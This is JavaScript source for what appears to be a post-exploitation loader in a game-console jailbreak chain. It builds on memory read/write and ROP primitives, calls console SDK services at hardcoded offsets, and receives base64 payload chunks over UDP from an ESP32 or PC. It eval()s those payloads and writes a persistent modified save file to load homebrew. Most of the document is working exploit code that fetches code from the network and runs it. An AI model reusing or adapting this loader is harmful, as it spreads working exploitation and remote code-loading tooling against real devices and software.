        // ==== UDP payload channel (LDN, fully offline) ====
        // Safe bulk read: one read64 per 8 bytes (read8 does a full read64 anyway).
        function fast_str(addr, len) {
            const codes = new Array(len);
            let i = 0;
            for (; i + 8 <= len; i += 8) {
                const v = read64(addr + BigInt(i));
                codes[i]     = Number(v & 0xffn);
                codes[i + 1] = Number((v >> 8n) & 0xffn);
                codes[i + 2] = Number((v >> 16n) & 0xffn);
                codes[i + 3] = Number((v >> 24n) & 0xffn);
                codes[i + 4] = Number((v >> 32n) & 0xffn);
                codes[i + 5] = Number((v >> 40n) & 0xffn);
                codes[i + 6] = Number((v >> 48n) & 0xffn);
                codes[i + 7] = Number((v >> 56n) & 0xffn);
            }
            for (; i < len; i++) codes[i] = Number(read8(addr + BigInt(i)));
            let s = "";
            for (let k = 0; k < len; k += 4096)
                s += String.fromCharCode.apply(null, codes.slice(k, k + 4096));
            return s;
        }

        function b64d(s) {
            const A = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
            const m = {};
            for (let i = 0; i < 64; i++) m[A[i]] = i;
            const o = [];
            let i = 0;
            while (i + 3 < s.length) {
                const c0 = m[s[i]], c1 = m[s[i+1]];
                const p2 = s[i+2] === "=", p3 = s[i+3] === "=";
                const c2 = p2 ? 0 : m[s[i+2]], c3 = p3 ? 0 : m[s[i+3]];
                const v = (c0 << 18) | (c1 << 12) | (c2 << 6) | c3;
                o.push((v >> 16) & 255);
                if (!p2) o.push((v >> 8) & 255);
                if (!p2 && !p3) o.push(v & 255);
                i += 4;
            }
            let r = "";
            for (let k = 0; k < o.length; k++) r += String.fromCharCode(o[k]);
            return r;
        }

        // Log helpers. A line's level decides whether the UI shows it:
        //   info   shown, grey      stage  shown, amber (a step in progress)
        //   ok     shown, green     err    shown, red
        //   debug  only in debug mode
        // The UI renders the text verbatim, so these strings are the screen.
        const LOG_D = ":";
        const LOG_I = ":";
        const LOG_S = ":";
        const LOG_O = ":";
        const LOG_E = ":";

        async function core_udp_loader() {
            const UD = 9027;
            const fd = socket(AF_INET, SOCK_DGRAM, 0);
            if (fd === -1n) { await log(LOG_E + "UDP socket failed"); return; }
            const rcvbuf = malloc(4);
            write32(rcvbuf, 512 * 1024);
            setsockopt(fd, SOL_SOCKET, 0x1002, rcvbuf, 4);   /* SO_RCVBUF */
            for (let i = 0; i < 16; i++) write8(sockaddr_in + BigInt(i), 0);
            write8(sockaddr_in, 16n);
            write8(sockaddr_in + 1n, 2n);
            write16(sockaddr_in + 2n, BigInt(((UD & 0xff) << 8) | (UD >> 8)));
            write32(sockaddr_in + 4n, 0n);
            if (bind(fd, sockaddr_in, 16) === -1n) { await log(LOG_E + "UDP bind failed (is the game lobby open?)"); return; }

            // Everything the exploit had to do with the heap is finished: the
            // socket exists and is bound. This is the first moment the panel may
            // be created. Before it, every DOM object changes the heap that
            // call_rop() builds its chain from, and the payload dies without
            // logging anything at all. "ROP setup finished" is not late enough
            // -- call_rop() is still used for the whole install that follows.
            //
            // Set the console timezone before the panel mounts. The first
            // stamped line would otherwise cache UTC.
            await probe_game_time();

            // Debug level: the panel drops it (it is a control message, not a
            // line of the transcript) and the serial log keeps it.
            await log(LOG_D + "MOUNT NOW");
            await log(LOG_I + "UDP transmitting, port 9027");

            const buf = malloc(2048);
            // The log relay writes whole lines here, and a line is up to 380
            // characters plus the sequence prefix and the UI counters suffix --
            // a little over 400, and the old 512-byte allocation was being
            // overrun. A write past the end lands in the block malloc returns
            // next, which is the receive buffer below: that is why chunks
            // arrived with their tails replaced by '?' while the payload on
            // flash was perfectly valid.
            const tx = malloc(2048);
            const tpl = [], js = [], cfs = [], start = [];
            let stages = ["persist"];
            let needT = 0, needJ = 0, needC = 0, needS = 0;
            let gotT = 0, gotJ = 0, gotC = 0, gotS = 0;
            let rx = 0, connected = false, finished = false, headerLogged = false;
            // Retransmission bookkeeping. "UDP repairing" used to be debug-only,
            // so a lossy lobby looked like a transfer that simply took longer.
            let repairRounds = 0, repairChunks = 0;
            // Damaged-packet counters. A chunk that arrives with the wrong
            // length used to be stored anyway, so the corruption surfaced much
            // later as "Base64 chunk invalid" during the write, with nothing
            // pointing at the packet that caused it.
            let badRx = 0, badChunks = 0;
            const started = Date.now();

            // The transmit buffer's size, in bytes. `tx` is allocated to this.
            // Kept as a named constant so a caller cannot silently exceed it:
            // every write past the end used to land in the next allocation,
            // which is the receive buffer.
            const TX_MAX = 2040;

            // The TCP log sink is registered before the peer connects, so this
            // is a box rather than a variable: `send` stays empty until the
            // socket exists, and the sink does nothing until then.

            function udp_tx(text) {
                let len = text.length;
                if (len > TX_MAX) len = TX_MAX;   // never write past tx
                // One write64 per eight bytes. write8 is a full ROP hop, and
                // a 380-byte log line used to cost 380 of them while the JS
                // thread could not paint.
                let i = 0;
                for (; i + 8 <= len; i += 8) {
                    let word = 0n;
                    for (let j = 7; j >= 0; --j)
                        word = (word << 8n) | BigInt(text.charCodeAt(i + j));
                    write64(tx + BigInt(i), word);
                }
                for (; i < len; ++i)
                    write8(tx + BigInt(i), BigInt(text.charCodeAt(i)));
                return send(fd, tx, len, 0) >= 0;
            }

            // Read the console timezone through the game SDK once, before
            // the CFS payload runs. Silent on failure: UTC is an acceptable
            // fallback and must never block the install pipeline.
            async function probe_game_time() {
                try {
                    call_rop(sdk_base + 0x14c960n);              // SM Initialize
                    const out = malloc(8), name = malloc(16);
                    write32(out, 0n);
                    write32(name, 0x656d6974n);                  // "time"
                    write32(name + 4n, 0x0000753an);             // ":u\0"
                    call_rop(sdk_base + 0x14cab0n, out, name);   // SM GetService
                    const timeHandle = Number(read32(out)) >>> 0;
                    if (!timeHandle) return;
                    function reply(p) {
                        const t0 = Number(read32(p)) >>> 0;
                        const t1 = Number(read32(p + 4n)) >>> 0;
                        let at = 8; const copies = [], moves = [];
                        if (t1 >>> 31) {
                            const sp = Number(read32(p + 8n)) >>> 0; at = 12;
                            if (sp & 1) at += 8;
                            let n = (sp >>> 1) & 15;
                            for (let i = 0; i < n; i++) { copies.push(Number(read32(p + BigInt(at))) >>> 0); at += 4; }
                            n = (sp >>> 5) & 15;
                            for (let i = 0; i < n; i++) { moves.push(Number(read32(p + BigInt(at))) >>> 0); at += 4; }
                        }
                        at += (t0 >>> 16 & 15) * 8;
                        at += ((t0 >>> 20 & 15) + (t0 >>> 24 & 15) + (t0 >>> 28 & 15)) * 12;
                        at = (at + 15) & ~15;
                        return {p, result: Number(read32(p + BigInt(at + 8))) >>> 0,
                            data: at + 16, copies, moves};
                    }
                    function send(handle, command, posix) {
                        const p = malloc(0x1000);
                        for (let i = 0; i < 0x40; i += 4) write32(p + BigInt(i), 0n);
                        write32(p, 4n);
                        write32(p + 4n, posix === undefined ? 8n : 10n);
                        write32(p + 0x10n, 0x49434653n);
                        write32(p + 0x18n, BigInt(command));
                        if (posix !== undefined) {
                            write32(p + 0x20n, BigInt(posix % 4294967296));
                            write32(p + 0x24n, BigInt(Math.floor(posix / 4294967296)));
                        }
                        call_rop(sdk_base + 0x14ba90n, BigInt(handle), p, 0x1000n);
                        return reply(p);
                    }
                    const clockReply = send(timeHandle, 0);
                    const tzReply = send(timeHandle, 3);
                    const clock = clockReply.moves[0] || clockReply.copies[0];
                    const tz = tzReply.moves[0] || tzReply.copies[0];
                    if (!clock || !tz) return;
                    const now = send(clock, 0);
                    const posix = Number(read32(now.p + BigInt(now.data))) +
                        Number(read32(now.p + BigInt(now.data + 4))) * 4294967296;
                    const cal = send(tz, 101, posix);
                    const offset = Number(read32(cal.p + BigInt(cal.data + 0x1C))) | 0;
                    if (cal.result || !offset) return;
                    // The calendar reply carries the offset in seconds. Keep
                    // the sign the SDK reports and let the UI convert; storing
                    // a pre-negated minutes value only moved the guesswork.
                    globalThis.__AUTOLOADER_TZ_OFFSET = offset / 60;
                } catch (e) {}
            }
            // Mirror every log line to the ESP32 serial console, which prints it
            // on its USB-Serial/JTAG. The board receives "L<seq>:<line>" on
            // :9027. This is a sink on the pipeline, not a redefinition of
            // window.log: wrapping the logger is what made three layers able to
            // hide each other's failures.
            //
            // Each line also carries the panel's counters, read before the panel
            // runs. The panel is one composited layer, so a repaint stall
            // freezes every number drawn inside it and a screenshot cannot tell
            // "not called" from "written but not shown". Read out of band, the
            // numbers do:
            //
            //   rows climbs, painted climbs  -> the panel is fine
            //   rows climbs, painted still   -> text written, no repaint
            //   rows frozen                  -> the panel is not called
            let _relay_seq = 0;
            function _ui_stats() {
                try {
                    const ui = globalThis.__CIV_UI_STATS__;
                    if (!ui) return "";
                    return " [ui rows=" + (ui.received || 0) +
                        " painted=" + (ui.painted || 0) +
                        " pct=" + Math.round(ui.percent || 0) + "]";
                } catch (e) {
                    return " [ui ?]";
                }
            }
            let _relay_failures = 0;
            function relay(record) {
                try {
                    // Debug detail is for the panel's verbose mode and a
                    // development build. Sending it to the board costs a
                    // synchronous datagram per line and floods the serial
                    // console during the timing-sensitive copy waves.
                    if (!record) return;
                    if (record.level === "debug" &&
                        globalThis.__CIVSWITCHFS_RELAY_DEBUG__ !== true) return;
                    if (_relay_failures >= 4) return;
                    let line = record.text;
                    if (!line) return;
                    // The suffix is measured, not assumed: it grows with the
                    // counters. Budget = buffer minus the sequence prefix,
                    // minus the level tag, minus the suffix.
                    const stats = _ui_stats();
                    const budget = TX_MAX - 12 - 2 - stats.length;
                    if (line.length > budget) line = line.slice(0, Math.max(0, budget));
                    // The level character is rebuilt from the record so the
                    // board sees the same tagged stream it always has: the
                    // serial log is the diagnostic view and keeps the level.
                    // This used to hard-code the info marker, so every serial
                    // line -- debug and errors included -- arrived as info.
                    const levelChar = (typeof LEVEL_CHARS !== "undefined" &&
                        LEVEL_CHARS[record.level]) || "\u000f";
                    const packet = "L" + (++_relay_seq) + ":" +
                        levelChar + ":" + line + stats;
                    // Sent once, not three times. udp_tx packs eight bytes per
                    // write64, so a 380-byte line is 48 ROP hops instead of
                    // 380. A failed datagram is retried only until the relay
                    // has failed four times in a row; a lost log line is
                    // acceptable, a lagging install is not.
                    if (udp_tx(packet)) _relay_failures = 0;
                    else _relay_failures++;
                } catch (e) {}
            }
            if (typeof addSink === "function") {
                // Third argument: replay what was logged before this relay
                // existed. It is registered once the socket is up, and a payload
                // that died earlier used to leave no trace at all -- that is how
                // a mount bug looked like a hang for three runs.
                addSink("serial", relay, true);
            }


            async function eval_payload(label, base64) {
                const src = b64d(base64);
                await log(LOG_S + "Downloading Autoloader Installer...");
                let ok = false;
                try { await eval(src); ok = true; } catch (e) {
                    await log(LOG_E + "Payload failed: " + e.message);
                    await log(LOG_D + e.stack);
                }
                await log(LOG_I + "file size " + src.length + " bytes");
                await log(LOG_I + "Installer downloaded.");
                return ok;
            }

            async function finish_install() {
                if (finished) return;
                finished = true;
                // What arrived and what was rejected, before anything is
                // written. Without this line a failed install said only that
                // some chunk was invalid, with no count of how many were.
                await log(LOG_I + "rx " + rx + " packets, " +
                    (gotT + gotJ + gotC + gotS) + " chunks stored, " +
                    badRx + " unreadable, " + badChunks + " rejected, " +
                    repairRounds + " repair round(s) for " + repairChunks +
                    " chunk(s), " + (Date.now() - started) + " ms");
                for (let k = 0; k < 3; k++) udp_tx("D");
                if (stages.includes("dev"))
                    globalThis.__CIVSWITCH_DEV__ = true;
                // Keep the caller informed: "I:OK" / "I:ERR" is what the PC
                // and NRO entry points wait for instead of reading the screen.
                let installOk = null;
                let installAttempted = false;
                let installFailed = false;
                const report = ok => {
                    installOk = ok;
                    if (!ok) installFailed = true;
                    for (let i = 0; i < 3; i++) udp_tx(ok ? "I:OK" : "I:ERR");
                };
                for (const stage of stages) {
                    if (stage === "dev") {
                        continue;
                    } else if (stage === "persist") {
                        installAttempted = true;
                        if (needJ && gotJ >= needJ && needT && gotT >= needT) {
                            await eval_payload("PERSIST", js.slice(0, needJ).join(""));
                            if (!window.__cfsPersistInstaller) {
                                await log(LOG_E + "Persist installer unavailable");
                                report(false);
                                continue;
                            }
                            const token = "ldn";
                            try {
                                // Offset is the sum of the chunks actually
                                // received, not index * 1100. The ESP32 sends
                                // 1400-byte chunks (the NRO sends 1100), and the
                                // hard-coded 1100 put every chunk at the wrong
                                // offset: the last one landed at 1214400 instead
                                // of 1545600, its "=" padding looked invalid,
                                // and the install aborted silently at
                                // "Installer downloaded.".
                                let offset = 0;
                                for (let i = 0; i < needT; i++) {
                                    const part = tpl[i] || "";
                                    if (!part) continue;
                                    window.__cfsPersistInstaller.stageChunk(
                                        token, i, offset, part);
                                    offset += part.length;
                                }
                                // Say so *before* the write. installFromTemplate
                                // assembles 1.2 MB, hashes it and writes it, and
                                // used to report nothing until it was done -- the
                                // screen looked frozen at "Installer downloaded."
                                // for the whole of it.
                                await log(LOG_S + "Installing Autoloader save...");
                                // This call is synchronous IPC. If fsp-srv stops
                                // answering there is no way back: the JS thread
                                // is inside the call and no timer can fire. Say
                                // where the wall is before hitting it.
                                await log(LOG_I +
                                    "Waiting for the save file system...");
                                await window.__cfsPersistInstaller.installFromTemplate();
                                report(true);
                            } catch (e) {
                                await log(LOG_E + "Persist install failed: " + e.message);
                                report(false);
                            }
                        } else {
                            await log(LOG_D + "stage persist skipped (missing blobs)");
                            report(false);
                        }
                    } else if (stage === "save") {
                        installAttempted = true;
                        if (needJ && gotJ >= needJ && needT && gotT >= needT) {
                            window.__tpl = tpl.slice(0, needT);
                            globalThis.__CIVCLASSIC_DONE = false;
                            const ok = await eval_payload(
                                "INSTALLER", js.slice(0, needJ).join(""));
                            if (ok && globalThis.__CIVCLASSIC_DONE) {
                                await log(LOG_S + "Installing Autoloader save...");
                                report(true);
                            } else {
                                await log(LOG_E + "Classic install failed");
                                report(false);
                            }
                        } else {
                            await log(LOG_D + "stage save skipped (missing blobs)");
                            report(false);
                        }
                    } else if (stage === "cfs") {
                        if (needC && gotC >= needC) {
                            await log(LOG_I + "SD card must contain hbmenu.nro, bootstrap.bin and kaihen/bin/...");
                            await eval_payload("CIVSWITCHFS", cfs.slice(0, needC).join(""));
                        } else {
                            await log(LOG_D + "stage cfs skipped (no blob)");
                        }
                    } else if (stage === "gate") {
                        const r = globalThis.__AUTOLOADER_RESULT;
                        await log(LOG_D + "stage gate " + JSON.stringify(r || null));
                    } else if (stage === "hen") {
                        if (needS && gotS >= needS) {
                            await eval_payload("START", start.slice(0, needS).join(""));
                        } else {
                            await log(LOG_D + "stage hen skipped (no blob)");
                        }
                    } else {
                        await log(LOG_D + "unknown stage " + stage);
                    }
                }
                if (installAttempted && (!installOk || installFailed)) {
                    await log(LOG_E + "Install failed; the save was not written");
                } else {
                    await log(LOG_O + "Install finished");
                    await log(LOG_O + "Restart Civ7 then Load Game");
                }
                // The loader below blocks inside recv() -- a synchronous ROP
                // call -- so the main thread never gets another chance to paint.
                // Everything written in the seconds after the last write() call
                // therefore stays off screen: the panel froze on FS#30 with the
                // install actually finished. Hand the compositor several real
                // frames before entering that loop.
                await settle_frames(6);
            }

            // Give the console time to actually paint. requestAnimationFrame
            // alone is not enough: it only schedules work for the next frame,
            // and this console composites on its own schedule. Alternating rAF
            // with a macrotask budget lets both the layout and the composition
            // complete.
            async function settle_frames(count) {
                for (let i = 0; i < count; i++) {
                    await new Promise(function (resolve) {
                        var raf = globalThis.requestAnimationFrame;
                        if (raf) raf(function () { setTimeout(resolve, 32); });
                        else setTimeout(resolve, 32);
                    });
                }
            }

            async function try_finish() {
                if (finished) return;
                if (needT && gotT < needT) return;
                if (needJ && gotJ < needJ) return;
                if (needC && gotC < needC) return;
                if (needS && gotS < needS) return;
                if (!needT && !needJ && !needC && !needS) return;
                await finish_install();
            }

            function request_missing() {
                let n = 0;
                for (let i = 0; i < needT && n < 96; i++)
                    if (!tpl[i]) { udp_tx("t" + i); n++; }
                for (let i = 0; i < needJ && n < 96; i++)
                    if (!js[i]) { udp_tx("j" + i); n++; }
                for (let i = 0; i < needC && n < 96; i++)
                    if (!cfs[i]) { udp_tx("k" + i); n++; }
                for (let i = 0; i < needS && n < 96; i++)
                    if (!start[i]) { udp_tx("s" + i); n++; }
                return n;
            }

            for (;;) {
                const n = Number(recv(fd, buf, 2048, 0));
                if (n <= 0) continue;
                rx++;
                if (rx === 1)
                    await log(LOG_I + "receiving the installer from the board");
                if (finished) continue;
                let s;
                try { s = fast_str(buf, n); } catch (e) { s = ""; }
                if (!s) { badRx++; continue; }
                try {
                    const c = s[0], p = s.indexOf(':');
                    if (c === 'M') {
                        stages = s.slice(1).split(',').filter(Boolean);
                        await log(LOG_D + "stages " + stages.join(","));
                        continue;
                    }
                    if (c === 'T' || c === 'J' || c === 'K' || c === 'S') {
                        const arr = c === 'T' ? tpl : c === 'J' ? js : c === 'K' ? cfs : start;
                        const i = +s.slice(1, p);
                        if (i >= 0 && !arr[i]) {
                            const body = s.slice(p + 1);
                            // Validate here, not at assembly time.
                            //
                            // A chunk is base64: every character must be in the
                            // alphabet, the length must be a multiple of four,
                            // and only the last chunk of a stream may carry
                            // padding. A chunk that fails is not stored, so the
                            // repair request sees a hole and asks for it again.
                            //
                            // This matters because a damaged chunk used to sit
                            // in the array looking present, so the install would
                            // run to completion and only then fail -- inside the
                            // write, with no way to retry. The damage was real
                            // and reproducible (one chunk, tail replaced by
                            // 0x3F), so the fix is to notice it on arrival.
                            let damaged = "";
                            if (body.length % 4) damaged = "length " + body.length;
                            else if (!/^[A-Za-z0-9+/]+={0,2}$/.test(body))
                                damaged = "invalid characters";
                            if (damaged) {
                                badChunks++;
                                // Info, not err: this chunk is re-requested
                                // and the run continues. An err line ends the
                                // panel, so a repaired packet used to leave a
                                // red "failed" bar behind a successful install.
                                if (badChunks <= 6)
                                    await log(LOG_I + "chunk " + c + i +
                                        " rejected (" + damaged + "); will re-request");
                                continue;
                            }
                            arr[i] = body;
                            if (c === 'T') gotT++;
                            else if (c === 'J') gotJ++;
                            else if (c === 'K') gotC++;
                            else gotS++;
                        }
                        await try_finish();
                    } else if (c === 'A') {
                        // Header forms:
                        //   A<t>:<j>:<c>:<s>:<ip>   (our ESP32 / Linux client)
                        //   A<t>:<j>:<ip>          (CivSwitchLDN-style client)
                        const fields = s.slice(1).split(':');
                        const last = fields[fields.length - 1] || '';
                        const hasIp = last.split('.').length === 4;
                        const nums = (hasIp ? fields.slice(0, -1) : fields)
                            .map(value => +value);
                        const ipText = hasIp ? last : '';
                        needT = nums[0] || 0;
                        needJ = nums[1] || 0;
                        needC = nums[2] || 0;
                        needS = nums[3] || 0;
                        if (ipText) globalThis.__AUTOLOADER_PEER_IP = ipText;
                        if (ipText && !connected) {
                            const ip = ipText.split('.');
                            if (ip.length === 4) {
                                for (let i = 0; i < 16; i++) write8(sockaddr_in + BigInt(i), 0);
                                write8(sockaddr_in, 16n);
                                write8(sockaddr_in + 1n, 2n);
                                write16(sockaddr_in + 2n, BigInt(((UD & 0xff) << 8) | (UD >> 8)));
                                write32(sockaddr_in + 4n,
                                    BigInt(+ip[0]) | (BigInt(+ip[1]) << 8n) |
                                    (BigInt(+ip[2]) << 16n) | (BigInt(+ip[3]) << 24n));
                                connected = connect(fd, sockaddr_in, 16) === 0n;
                            }
                        }
                        if (!headerLogged) {
                            headerLogged = true;
                            await log(LOG_D + "UDP header tpl=" + needT +
                                " js=" + needJ + " cfs=" + needC +
                                " s=" + needS + (connected ? " (nak)" : ""));
                        }
                    } else if (c === 'G') {
                        if (!connected) {
                            await log(LOG_D + "UDP no return path; cannot request missing chunks");
                            continue;
                        }
                        const miss = request_missing();
                        if (miss) {
                            repairRounds++;
                            repairChunks += miss;
                            await log(LOG_I + "UDP repairing " + miss +
                                " chunk(s) rx=" + rx);
                        } else {
                            await try_finish();
                        }
                    }
                } catch (e) { await log(LOG_D + "udp rx: " + e.message); }
            }
        }
        core_udp_loader();
